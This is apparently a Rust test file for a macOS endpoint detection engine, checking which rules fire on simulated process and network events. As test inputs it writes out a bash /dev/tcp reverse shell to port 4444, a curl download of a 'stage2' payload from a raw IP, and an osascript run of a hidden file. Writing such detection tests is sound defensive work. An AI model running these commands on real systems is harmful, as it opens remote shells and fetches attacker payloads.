use std::path::Path;

use chrono::{DateTime, Utc};
use nightjar_detect::{Alert, Ctx, Engine, ProcInfo, Val};
use nightjar_proto::{Body, Direction, Event, ProcKey, Process, Signing};

fn engine() -> Engine {
    Engine::load_dir(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/macos")).unwrap()
}

fn signed(pid: i32, ver: u64, path: &str, parent: Option<&Process>) -> Process {
    Process {
        key: ProcKey::new(pid, ver),
        pid,
        ppid: parent.map(|x| x.pid).unwrap_or(1),
        parent: parent.map(|x| x.key.clone()),
        responsible: None,
        path: path.into(),
        uid: 501,
        euid: 501,
        start_time: None,
        tty: None,
        signing: Signing {
            signing_id: Some(path.rsplit('/').next().unwrap().into()),
            team_id: None,
            platform_binary: path.starts_with("/usr/") || path.starts_with("/bin/"),
            cdhash: Some("ab".into()),
            adhoc: false,
        },
    }
}

fn unsigned(pid: i32, path: &str, parent: &Process) -> Process {
    Process { signing: Signing { adhoc: true, ..Signing::default() }, ..signed(pid, 1, path, Some(parent)) }
}

fn shell() -> Process {
    let term = signed(400, 1, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", None);
    signed(500, 2, "/bin/zsh", Some(&term))
}

fn net(local: &str, remote: &str, direction: Direction) -> Body {
    Body::Network { protocol: "tcp".into(), local: local.into(), remote: remote.into(), direction }
}

struct Feed {
    eng: Engine,
    t: i64,
    id: i64,
}

impl Feed {
    fn new() -> Self {
        Self { eng: engine(), t: 1_766_000_000, id: 0 }
    }
    fn send(&mut self, actor: &Process, body: Body) -> Vec<String> {
        self.t += 1;
        self.id += 1;
        let ev = Event {
            host: "mac".into(),
            seq: self.id as u64,
            time: DateTime::<Utc>::from_timestamp(self.t, 0).unwrap(),
            actor: actor.clone(),
            body,
        };
        let alerts: Vec<Alert> = self.eng.evaluate(&ev, self.id, &());
        alerts.into_iter().map(|a| a.rule).collect()
    }
    fn exec(&mut self, parent: &Process, img: &Process, args: &[&str]) -> Vec<String> {
        self.send(
            parent,
            Body::Fork {
                child: signed(img.pid, img.key.0.rsplit('.').next().unwrap().parse::<u64>().unwrap() - 1, &parent.path, Some(parent)),
            },
        );
        self.send(
            parent,
            Body::Exec {
                target: img.clone(),
                args: args.iter().map(|s| s.to_string()).collect(),
                cwd: Some("/tmp".into()),
                script: None,
            },
        )
    }
}

fn field(body: Body, name: &str) -> Vec<Val> {
    let sh = shell();
    let ev = Event { host: "mac".into(), seq: 0, time: Utc::now(), actor: sh.clone(), body };
    let me = ProcInfo::from_process(&sh, vec![]);
    Ctx { ev: &ev, subject: me.clone(), actor: me, parent: None, ancestors: vec![] }.field(name)
}

#[test]
fn network_fields_split_addresses_and_direction() {
    let v6 = || net("[::1]:51000", "[2001:db8::7]:443", Direction::Outbound);
    assert_eq!(field(v6(), "remote_ip"), vec![Val::S("2001:db8::7".into())]);
    assert_eq!(field(v6(), "remote_port"), vec![Val::N(443)]);
    assert_eq!(field(v6(), "local_ip"), vec![Val::S("::1".into())]);
    assert_eq!(field(v6(), "local_port"), vec![Val::N(51000)]);
    assert_eq!(field(v6(), "direction"), vec![Val::S("outbound".into())]);

    let listen = || net("0.0.0.0:8080", "", Direction::Listen);
    assert!(field(listen(), "remote_ip").is_empty() && field(listen(), "remote_port").is_empty(), "a listener has no peer");
    assert_eq!(field(listen(), "local_port"), vec![Val::N(8080)]);
    assert_eq!(field(listen(), "direction"), vec![Val::S("listen".into())]);
    assert!(field(Body::FileCreate { path: "/tmp/a".into() }, "remote_port").is_empty());
}

#[test]
fn bash_dev_tcp_reverse_shell_trips_both_shell_rules() {
    let mut f = Feed::new();
    let sh = shell();
    let bash = signed(600, 2, "/bin/bash", Some(&sh));
    f.exec(&sh, &bash, &["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"]);
    let got = f.send(&bash, net("192.168.1.20:50111", "203.0.113.9:4444", Direction::Outbound));
    assert!(got.contains(&"shell-outbound-connection".to_string()), "{got:?}");
    assert!(got.contains(&"interpreter-to-reverse-shell-port".to_string()), "{got:?}");
}

#[test]
fn python_to_port_443_is_quiet_but_to_4444_is_critical() {
    let mut f = Feed::new();
    let sh = shell();
    let py = signed(610, 2, "/usr/bin/python3", Some(&sh));
    f.exec(&sh, &py, &["python3", "app.py"]);
    assert!(f.send(&py, net("192.168.1.20:50200", "151.101.0.223:443", Direction::Outbound)).is_empty());
    let got = f.send(&py, net("192.168.1.20:50201", "198.51.100.4:4444", Direction::Outbound));
    assert_eq!(got, vec!["interpreter-to-reverse-shell-port"]);
}

#[test]
fn loopback_and_inbound_shell_sockets_are_not_flagged() {
    let mut f = Feed::new();
    let sh = shell();
    assert!(f.send(&sh, net("127.0.0.1:50300", "127.0.0.1:8000", Direction::Outbound)).is_empty());
    assert!(f.send(&sh, net("[::1]:50301", "[::1]:8000", Direction::Outbound)).is_empty());
    assert!(f.send(&sh, net("192.168.1.20:22", "10.0.0.5:50000", Direction::Inbound)).is_empty());
}

#[test]
fn unsigned_listener_on_all_interfaces_but_not_on_loopback() {
    let mut f = Feed::new();
    let sh = shell();
    let implant = unsigned(620, "/Users/u/Library/Caches/.helper", &sh);
    assert!(f.send(&implant, net("127.0.0.1:7000", "", Direction::Listen)).is_empty(), "loopback-only listeners are local");
    assert_eq!(f.send(&implant, net("0.0.0.0:7001", "", Direction::Listen)), vec!["unsigned-process-listening"]);
    let sshd = signed(630, 1, "/usr/sbin/sshd", None);
    assert!(f.send(&sshd, net("0.0.0.0:22", "", Direction::Listen)).is_empty(), "signed servers are fine");
}

#[test]
fn osascript_reaching_the_internet_is_flagged() {
    let mut f = Feed::new();
    let sh = shell();
    let osa = signed(640, 2, "/usr/bin/osascript", Some(&sh));
    f.exec(&sh, &osa, &["osascript", "-l", "JavaScript", "/tmp/.s"]);
    assert_eq!(f.send(&osa, net("192.168.1.20:50400", "45.61.0.10:443", Direction::Outbound)), vec!["osascript-outbound-connection"]);
}

#[test]
fn curl_to_a_bare_ip_uses_the_exec_command_line() {
    let mut f = Feed::new();
    let sh = shell();
    let by_name = signed(650, 2, "/usr/bin/curl", Some(&sh));
    f.exec(&sh, &by_name, &["curl", "-fsSL", "https://example.com/install.sh"]);
    assert!(f.send(&by_name, net("192.168.1.20:50500", "93.184.216.34:443", Direction::Outbound)).is_empty());

    let by_ip = signed(651, 2, "/usr/bin/curl", Some(&sh));
    f.exec(&sh, &by_ip, &["curl", "-o", "/tmp/x", "http://45.61.0.10:8080/stage2"]);
    assert_eq!(f.send(&by_ip, net("192.168.1.20:50501", "45.61.0.10:8080", Direction::Outbound)), vec!["download-tool-to-raw-ip"]);

    let local = signed(652, 2, "/usr/bin/curl", Some(&sh));
    f.exec(&sh, &local, &["curl", "http://127.0.0.1:8000/"]);
    assert!(f.send(&local, net("127.0.0.1:50502", "127.0.0.1:8000", Direction::Outbound)).is_empty());
}
